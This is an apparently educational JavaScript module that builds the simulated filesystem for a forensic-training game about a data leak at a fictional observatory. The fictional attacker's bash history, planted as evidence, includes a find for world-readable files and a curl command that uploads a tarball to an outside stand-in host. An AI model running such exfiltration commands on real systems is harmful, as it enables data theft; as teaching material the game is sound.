// Builds the initial virtual filesystem for case IR-0315.
// Every path, owner, mode and timestamp here is part of the evidence chain
// described in docs/CASE_DESIGN.md, so change them together.

import { buildAuthLog, buildEgressLog, buildBadgeExport, FACTS } from './logs.js';
import { modeString, fileSize } from '../terminal/vfs.js';
import { lsDate } from '../terminal/commands/util.js';
import { COMMANDS } from '../terminal/commands/index.js';

export const PATHS = {
  home: '/home/investigator',
  briefing: '/cases/IR-0315/briefing.txt',
  authLog: '/var/log/auth.log',
  egressLog: '/var/log/egress.log',
  exposed: '/srv/research/lantern/orbit_solutions_v3.csv',
  staging: '/tmp/.cache',
  stagedCopy: '/tmp/.cache/orbit_solutions_v3.csv',
  shadow: '/etc/shadow',
};

const t = (s) => ({ mtime: s, atime: s, ctime: s });

function dir(owner, group, mode, time, children = {}, extra = {}) {
  return { type: 'dir', mode, owner, group, ...t(time), ...extra, children };
}
function file(owner, group, mode, time, content, extra = {}) {
  return { type: 'file', mode, owner, group, ...t(time), ...extra, content };
}
const text = (s) => s.replace(/^\n/, '').replace(/\n?$/, '\n');

// ------------------------------------------------------------------ documents

const WELCOME = text(`
Welcome, investigator.

You are logged into archive01, the research archive server at Halcyon Ridge
Observatory. (This is a simulated terminal in your browser. Nothing here touches
a real computer, and nothing you type can break anything permanently.)

How the terminal works
  You type a command and press Enter. The command prints its answer below.
  Try these, one at a time:

    pwd           where am I?  (prints your current directory)
    ls            what is in this directory?
    cd inbox      move into the folder called "inbox"
    cat FILE      print a file, e.g.  cat from_priya.txt
    help          every command the simulation supports

Your inbox has a message from Priya, the systems lead. Start there.
`);

const FROM_PRIYA = text(`
From:    Priya Ramaswamy <systems lead>
Sent:    Sun 15 Mar 2026 09:20
Subject: IR-0315, thanks for coming in

Thanks for taking this on a Sunday. Your briefing is filed at:

    /cases/IR-0315/briefing.txt

That is an ABSOLUTE path: it starts with "/", the root of the filesystem, so
it works from wherever you are:

    cat /cases/IR-0315/briefing.txt

You can also walk there. A path WITHOUT a leading "/" is RELATIVE, meaning it
starts from your current directory (check it with pwd). ".." means "one level up".
From your inbox folder (/home/investigator/inbox) this is the same file:

    cat ../../../cases/IR-0315/briefing.txt

Or move in steps:   cd /cases/IR-0315    then    ls    then    cat briefing.txt

- Priya
`);

const HIDDEN_TIP = text(`
You found a hidden file! Names that start with a dot are hidden from a plain
"ls". Use "ls -a" to see them. Attackers like hidden names too...
`);

const BRIEFING = text(`
==================================================================
 HALCYON RIDGE OBSERVATORY, INCIDENT BRIEFING   (fictional case)
==================================================================
 Case:             IR-0315
 Reported:         2026-03-15 08:12 by Dr. Imani Okafor
                   (Principal Investigator, Project LANTERN)
 Affected system:  archive01  (research archive server)

 WHAT HAPPENED
   At 07:40 a partner observatory emailed Dr. Okafor a link to an
   anonymous forum post. It contained rows of LANTERN's unreleased
   orbit solutions for newly found near-Earth objects. That data has
   never officially left archive01. Somebody took a copy.

 YOUR OBJECTIVES
   1. Work out how someone got into archive01.
   2. Find which research file was exposed, and why it could be read.
   3. Trace where the data went.
   4. Close the hole without destroying evidence.

 FIRST EVIDENCE LOCATION
   /var/log/auth.log    Every SSH login attempt on archive01 is
                        recorded here: failures and successes.

 NETWORK NOTES
   Observatory addresses are 10.20.0.0/16.
   VPN users get 10.20.9.x addresses.
   Anything else comes from outside the observatory.

 MORE MATERIAL
   /cases/IR-0315/evidence/   statements, badge records, collected files
   /cases/IR-0315/snapshot/   permissions as found at 09:15, before any
                              changes. Keep this for the report.

 Treat every finding as a lead until the evidence supports it.
                                      Priya Ramaswamy, Systems Lead
`);

const STATEMENT_TBRANDT = text(`
STATEMENT: Theo Brandt, day-shift telescope operator
Taken by phone by P. Ramaswamy, 2026-03-15 09:05

"I worked Saturday from about eight until six. I logged into archive01 from
the control-room workstation a couple of times to upload the night plan.
I badged out just after six and drove to my sister's place for the weekend.
I haven't touched a computer since. I don't have the VPN on my laptop.

I'm not in the research group, so I can't open LANTERN data. At least I
didn't think I could.

Honestly, my archive password is a variation of one I used on a stargazing
forum. That forum announced a breach in February. I never changed it."
`);

const STATEMENT_IOKAFOR = text(`
STATEMENT: Dr. Imani Okafor, Principal Investigator, Project LANTERN
Taken in person by P. Ramaswamy, 2026-03-15 09:10

"On Thursday the 12th the reduction pipeline kept failing with 'Permission
denied' when it tried to write orbit_solutions_v3.csv. The submission
deadline was that evening, so I ran chmod 666 on the file to get the run to
finish. I meant to set it back to 640 afterwards and forgot.

I never changed the permissions on the draft paper, discovery_draft.tex.

Only the research group should be able to read LANTERN data."
`);

const CUSTODY = text(`
CHAIN OF CUSTODY: IR-0315
Item  Collected (UTC)    By          Source -> stored copy
----  -----------------  ----------  --------------------------------------------------
E1    2026-03-15 08:44   pramaswamy  /home/tbrandt/.bash_history -> evidence/tbrandt.bash_history
E2    2026-03-15 08:55   pramaswamy  door badge system export   -> evidence/badge_export.csv
E3    2026-03-15 09:05   pramaswamy  phone interview            -> evidence/statement_tbrandt.txt
E4    2026-03-15 09:10   pramaswamy  interview                  -> evidence/statement_iokafor.txt
E5    2026-03-15 09:15   pramaswamy  ls -la and stat of lantern -> snapshot/

The live system has NOT been imaged yet. Do not delete or modify anything
you find. Record it in your notes so it can be collected properly.
`);

const BASH_HISTORY = text(`
ls
cat night_plan_0314.txt
exit
ls -l
cat night_plan_0314.txt
exit
whoami
id
hostname
ls /srv/research
ls -l /srv/research/lantern
cat /srv/research/lantern/discovery_draft.tex
find /srv/research -type f -perm -o+r
mkdir /tmp/.cache
cp /srv/research/lantern/orbit_solutions_v3.csv /tmp/.cache/
cd /tmp/.cache
tar -czf sky.tgz orbit_solutions_v3.csv
curl -s -T sky.tgz https://198.51.100.23/drop/
rm sky.tgz
exit
`);

const POLICY = text(`
HALCYON RIDGE OBSERVATORY: RESEARCH DATA PERMISSIONS POLICY (rev. 4)

  Research data files ......... 640   owner rw-  group r--  other ---
  Draft papers ................ 640   owner rw-  group r--  other ---
  Project directories ......... 755   (listing allowed, data protected per file)
  Public outreach material .... 644   (anyone may read)

  "Other" means every account on the system that is neither the owner nor in
  the file's group, including any account an attacker manages to log in as.
  Never use 666 or 777 on research data, not even "just for a minute".
`);

const LANTERN_README = text(`
PROJECT LANTERN: near-Earth object orbit survey
PI: Dr. Imani Okafor        Group: research

  orbit_solutions_v3.csv   current orbit solutions (EMBARGOED until publication)
  orbit_solutions_v2.csv   previous run (embargoed)
  discovery_draft.tex      paper draft (embargoed)
  observing_schedule.txt   public observing schedule
  pipeline/                reduction pipeline and its run log
`);

const ORBITS = text(`
object_id,epoch_mjd,a_au,e,i_deg,node_deg,peri_deg,M_deg,H_mag,quality
LTN-2026-A001,61100.0,1.0841,0.2215,4.118,201.554,88.031,312.774,22.4,A
LTN-2026-A002,61100.0,1.3127,0.4402,11.902,15.220,274.118,77.410,21.1,A
LTN-2026-A003,61100.0,0.9216,0.1180,2.774,330.871,140.625,190.003,24.0,B
LTN-2026-A004,61100.0,2.0417,0.5513,7.330,98.405,11.902,45.338,19.8,A
LTN-2026-A005,61100.0,1.1733,0.3021,21.650,277.019,302.447,268.115,23.2,C
LTN-2026-A006,61100.0,1.5590,0.6127,5.091,144.700,60.812,14.957,20.6,A
# [simulation] 1,284,331 further rows are not shown in this training excerpt.
`);

const PIPELINE_LOG = text(`
2026-03-12 16:11:40 reduce_orbits: run 0312-b starting (svc_pipeline via cron wrapper)
2026-03-12 16:18:02 reduce_orbits: ERROR writing orbit_solutions_v3.csv: Permission denied
2026-03-12 16:18:02 reduce_orbits: run 0312-b aborted
2026-03-12 16:19:15 reduce_orbits: run 0312-c starting (svc_pipeline, restarted by iokafor)
2026-03-12 16:20:05 reduce_orbits: wrote orbit_solutions_v3.csv (1,284,337 rows)
2026-03-12 16:20:06 reduce_orbits: run 0312-c finished OK
`);

const SSHD = text(`
# /etc/ssh/sshd_config (excerpt, simulated)
Port 22
PermitRootLogin no
PubkeyAuthentication yes
# TODO(pramaswamy): switch the operators to keys and turn this off
PasswordAuthentication yes
MaxAuthTries 6
`);

const PASSWD = text(`
root:x:0:0:root:/root:/bin/bash
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
svc_pipeline:x:997:997:LANTERN reduction pipeline:/var/lib/pipeline:/usr/sbin/nologin
svc_weather:x:998:998:Weather station telemetry:/var/lib/weather:/usr/sbin/nologin
investigator:x:1001:1001:Incident Investigator:/home/investigator:/bin/bash
iokafor:x:1002:1002:Dr. Imani Okafor:/home/iokafor:/bin/bash
tbrandt:x:1003:1003:Theo Brandt:/home/tbrandt:/bin/bash
pramaswamy:x:1004:1004:Priya Ramaswamy:/home/pramaswamy:/bin/bash
lnakamura:x:1005:1005:Leo Nakamura:/home/lnakamura:/bin/bash
`);

const GROUP = text(`
root:x:0:
adm:x:4:investigator,pramaswamy
sudo:x:27:investigator,pramaswamy
backup:x:34:
shadow:x:42:
svc_pipeline:x:997:
svc_weather:x:998:
investigator:x:1001:
iokafor:x:1002:
tbrandt:x:1003:
pramaswamy:x:1004:
lnakamura:x:1005:
research:x:2001:iokafor,lnakamura
observers:x:2002:tbrandt,lnakamura
forensics:x:3001:investigator,pramaswamy
`);

// Password hashes are fictional placeholders.
const SHADOW = text(`
root:!:20100:0:99999:7:::
backup:*:20100:0:99999:7:::
svc_pipeline:*:20100:0:99999:7:::
svc_weather:*:20100:0:99999:7:::
investigator:$y$j9T$simSALTinv$Zm9yZW5zaWNzLW9ubHktcGxhY2Vob2xkZXI:20527:0:99999:7:::
iokafor:$y$j9T$simSALTiok$bm90LWEtcmVhbC1oYXNoLWp1c3QtYS1nYW1l:20410:0:99999:7:::
tbrandt:$y$j9T$simSALTtbr$c2F0dXJuLXZhcmlhbnQtZnJvbS0yMDIx:20122:0:99999:7:::
pramaswamy:$y$j9T$simSALTpra$a2V5cy1wbGVhc2UtYWxsLWtleXM:20480:0:99999:7:::
lnakamura:$y$j9T$simSALTlna$Y29tZXRzLWFyZS1jb29s:20444:0:99999:7:::
`);

const SYSLOG = text(`
Mar 15 01:00:01 archive01 CRON[1402]: (backup) CMD (/usr/local/bin/nightly-backup)
Mar 15 01:30:35 archive01 nightly-backup[1403]: backup to 10.20.0.12 finished OK (6.4 GiB)
Mar 15 03:00:00 archive01 systemd[1]: Starting Daily apt download activities...
Mar 15 03:00:12 archive01 systemd[1]: apt-daily.service: Deactivated successfully.
Mar 15 06:25:01 archive01 systemd[1]: Starting Rotate log files...
Mar 15 06:25:02 archive01 systemd[1]: logrotate.service: Deactivated successfully.
`);

// ------------------------------------------------------------------ snapshot (as found at 09:15)

function snapshotListing(lantern, parentNode) {
  const entries = [
    ['.', lantern],
    ['..', parentNode],
    ...Object.keys(lantern.children)
      .sort((a, b) => a.toLowerCase().localeCompare(b.toLowerCase()))
      .map((n) => [n, lantern.children[n]]),
  ];
  const rows = entries.map(([name, n]) => ({
    mode: modeString(n),
    links: String(n.type === 'dir' ? 2 + Object.values(n.children).filter((c) => c.type === 'dir').length : 1),
    owner: n.owner,
    group: n.group,
    size: String(fileSize(n)),
    date: lsDate(n.mtime),
    name,
  }));
  const w = (k) => Math.max(...rows.map((r) => r[k].length));
  const total = entries.reduce((s, [, n]) => s + Math.ceil(fileSize(n) / 4096) * 4, 0);
  return [
    'SNAPSHOT: captured by pramaswamy at 2026-03-15 09:15 (before any changes)',
    '$ ls -la /srv/research/lantern',
    `total ${total}`,
    ...rows.map(
      (r) =>
        `${r.mode} ${r.links.padStart(w('links'))} ${r.owner.padEnd(w('owner'))} ${r.group.padEnd(w('group'))} ${r.size.padStart(w('size'))} ${r.date} ${r.name}`,
    ),
  ].join('\n') + '\n';
}

function snapshotStat(n) {
  return text(`
SNAPSHOT: captured by pramaswamy at 2026-03-15 09:15 (before any changes)
$ stat /srv/research/lantern/orbit_solutions_v3.csv
  File: /srv/research/lantern/orbit_solutions_v3.csv
  Size: ${String(fileSize(n)).padEnd(12)} Blocks: ${String(Math.ceil(fileSize(n) / 512)).padEnd(10)} IO Block: 4096   regular file
Access: (0666/-rw-rw-rw-)  Uid: ( 1002/ iokafor)   Gid: ( 2001/research)
Access: ${n.atime}.000000000 +0000
Modify: ${n.mtime}.000000000 +0000
Change: ${n.ctime}.000000000 +0000
 Birth: -

Reading the permission string -rw-rw-rw-
  -    regular file (d would mean directory)
  rw-  owner  (iokafor)    may read and write
  rw-  group  (research)   may read and write
  rw-  other  (everyone)   may read and write   <- the exposure
`);
}

// ------------------------------------------------------------------ the tree

export function buildWorld() {
  const orbit = file('iokafor', 'research', 0o666, '2026-03-12 16:20:05', ORBITS, {
    size: 118407331,
    atime: '2026-03-15 02:33:51',
  });

  const lantern = dir('iokafor', 'research', 0o755, '2026-03-13 21:44:10', {
    'README.txt': file('iokafor', 'research', 0o644, '2026-02-02 11:04:51', LANTERN_README),
    'orbit_solutions_v3.csv': orbit,
    'orbit_solutions_v2.csv': file('iokafor', 'research', 0o640, '2026-02-20 10:12:33', ORBITS.replace(/,A\n/g, ',B\n'), {
      size: 96233410,
    }),
    'discovery_draft.tex': file(
      'iokafor',
      'research',
      0o640,
      '2026-03-13 21:44:10',
      text(`
\\documentclass{aastex631}
\\title{LANTERN I: Six Previously Unknown Near-Earth Objects}
\\author{I. Okafor, L. Nakamura}
% EMBARGOED - do not circulate
\\begin{abstract}
We report orbit solutions for six near-Earth objects found in the LANTERN survey...
\\end{abstract}
`),
    ),
    'observing_schedule.txt': file(
      'iokafor',
      'research',
      0o644,
      '2026-03-10 09:00:00',
      text(`
LANTERN public observing schedule, March 2026
  Mar 14-15  field L-07  (weather permitting)
  Mar 21-22  field L-08
  Public star party: Mar 28, 20:00, visitor centre
`),
    ),
    pipeline: dir('iokafor', 'research', 0o755, '2026-03-12 16:20:06', {
      'reduce_orbits.sh': file('iokafor', 'research', 0o755, '2026-01-28 15:30:00', text(`
#!/bin/sh
# (simulated) LANTERN orbit reduction wrapper
reduce_orbits --input raw/ --output ../orbit_solutions_v3.csv
`)),
      'run.log': file('iokafor', 'research', 0o644, '2026-03-12 16:20:06', PIPELINE_LOG),
    }),
  });

  const research = dir('root', 'research', 0o755, '2026-02-02 11:00:00', {
    'POLICY.txt': file('root', 'root', 0o644, '2026-01-05 10:00:00', POLICY),
    lantern,
    aurora_spectra: dir('iokafor', 'research', 0o750, '2026-03-02 14:10:00', {
      'spectra_index.csv': file('iokafor', 'research', 0o640, '2026-03-02 14:10:00', 'run,date,filter\n'),
    }),
    public_outreach: dir('lnakamura', 'research', 0o755, '2026-03-09 12:00:00', {
      'star_party_2026.txt': file('lnakamura', 'research', 0o644, '2026-03-09 12:00:00', text(`
Halcyon Ridge public star party: Saturday 28 March, 20:00.
Bring warm clothes. Red torches only, please!
`)),
    }),
  });

  const evidenceFile = (time, content) => file('pramaswamy', 'forensics', 0o440, time, content);

  const cases = dir('root', 'root', 0o755, '2026-03-15 08:30:00', {
    'IR-0315': dir('pramaswamy', 'forensics', 0o750, '2026-03-15 09:15:40', {
      'briefing.txt': file('pramaswamy', 'forensics', 0o640, '2026-03-15 08:39:12', BRIEFING),
      evidence: dir('pramaswamy', 'forensics', 0o750, '2026-03-15 09:10:30', {
        'tbrandt.bash_history': evidenceFile('2026-03-15 08:44:10', BASH_HISTORY),
        'badge_export.csv': evidenceFile('2026-03-15 08:55:02', buildBadgeExport()),
        'statement_tbrandt.txt': evidenceFile('2026-03-15 09:05:41', STATEMENT_TBRANDT),
        'statement_iokafor.txt': evidenceFile('2026-03-15 09:10:30', STATEMENT_IOKAFOR),
        'chain_of_custody.txt': evidenceFile('2026-03-15 09:15:40', CUSTODY),
      }),
      snapshot: dir('pramaswamy', 'forensics', 0o750, '2026-03-15 09:15:40', {
        'lantern_ls.txt': evidenceFile('2026-03-15 09:15:02', snapshotListing(lantern, research)),
        'orbit_stat.txt': evidenceFile('2026-03-15 09:15:20', snapshotStat(orbit)),
      }),
    }),
  });

  const tmp = dir('root', 'root', 0o1777, '2026-03-15 02:33:40', {
    '.cache': dir('tbrandt', 'tbrandt', 0o755, '2026-03-15 02:38:02', {
      'orbit_solutions_v3.csv': file('tbrandt', 'tbrandt', 0o644, '2026-03-15 02:33:51', ORBITS, {
        size: 118407331,
        atime: '2026-03-15 02:35:10',
      }),
    }),
    'weather_cache.json': file('svc_weather', 'svc_weather', 0o644, '2026-03-15 09:15:07', '{"wind_kph": 12, "humidity": 41, "dome": "closed"}\n'),
    'systemd-private-chronyd': dir('root', 'root', 0o700, '2026-03-10 07:00:00', {}),
  });

  const bin = dir(
    'root',
    'root',
    0o755,
    '2026-01-05 10:00:00',
    Object.fromEntries(
      Object.keys(COMMANDS)
        .sort()
        .map((n) => [n, file('root', 'root', 0o755, '2026-01-05 10:00:00', `(simulated program: try "help ${n}")\n`)]),
    ),
  );

  return dir('root', 'root', 0o755, '2026-01-05 10:00:00', {
    bin,
    cases,
    dev: dir('root', 'root', 0o755, '2026-03-10 07:00:00', {
      null: file('root', 'root', 0o666, '2026-03-10 07:00:00', ''),
    }),
    etc: dir('root', 'root', 0o755, '2026-03-14 23:11:30', {
      hostname: file('root', 'root', 0o644, '2026-01-05 10:00:00', 'archive01\n'),
      'os-release': file('root', 'root', 0o644, '2026-01-05 10:00:00', 'NAME="ArchiveOS"\nPRETTY_NAME="ArchiveOS 12 (simulated for Cyber Detective)"\nID=archiveos\n'),
      motd: file('root', 'root', 0o644, '2026-01-05 10:00:00', 'Halcyon Ridge Observatory: authorised users only. Activity is logged.\n'),
      passwd: file('root', 'root', 0o644, '2026-02-03 09:00:00', PASSWD),
      group: file('root', 'root', 0o644, '2026-02-03 09:00:00', GROUP),
      shadow: file('root', 'shadow', 0o640, '2026-02-03 09:00:00', SHADOW),
      ssh: dir('root', 'root', 0o755, '2026-01-05 10:00:00', {
        sshd_config: file('root', 'root', 0o644, '2026-01-05 10:00:00', SSHD),
      }),
    }),
    home: dir('root', 'root', 0o755, '2026-02-03 09:00:00', {
      investigator: dir('investigator', 'investigator', 0o755, '2026-03-15 09:20:00', {
        'welcome.txt': file('investigator', 'investigator', 0o644, '2026-03-15 09:20:00', WELCOME),
        '.hidden_tip': file('investigator', 'investigator', 0o644, '2026-03-15 09:20:00', HIDDEN_TIP),
        inbox: dir('investigator', 'investigator', 0o755, '2026-03-15 09:20:00', {
          'from_priya.txt': file('investigator', 'investigator', 0o644, '2026-03-15 09:20:00', FROM_PRIYA),
        }),
      }),
      iokafor: dir('iokafor', 'iokafor', 0o750, '2026-03-15 08:31:12', {
        '.bash_history': file('iokafor', 'iokafor', 0o600, '2026-03-15 08:31:12', 'ls -l /srv/research/lantern\n'),
      }),
      tbrandt: dir('tbrandt', 'tbrandt', 0o750, '2026-03-15 02:41:09', {
        '.bash_history': file('tbrandt', 'tbrandt', 0o600, '2026-03-15 02:41:09', BASH_HISTORY),
        'night_plan_0314.txt': file('tbrandt', 'tbrandt', 0o644, '2026-03-14 17:03:20', 'Night plan 14-15 Mar: field L-07, dome open 19:30 if humidity < 70%.\n'),
      }),
      pramaswamy: dir('pramaswamy', 'pramaswamy', 0o750, '2026-03-15 08:20:15', {}),
      lnakamura: dir('lnakamura', 'lnakamura', 0o750, '2026-03-14 15:55:48', {}),
    }),
    root: dir('root', 'root', 0o700, '2026-03-14 23:11:30', {}),
    srv: dir('root', 'root', 0o755, '2026-01-05 10:00:00', { research }),
    tmp,
    var: dir('root', 'root', 0o755, '2026-01-05 10:00:00', {
      log: dir('root', 'root', 0o755, '2026-03-15 09:28:03', {
        'auth.log': file('root', 'adm', 0o640, '2026-03-15 09:28:03', buildAuthLog()),
        'egress.log': file('root', 'adm', 0o640, '2026-03-15 09:15:07', buildEgressLog()),
        syslog: file('root', 'adm', 0o640, '2026-03-15 06:25:02', SYSLOG),
      }),
    }),
  });
}

export { FACTS };
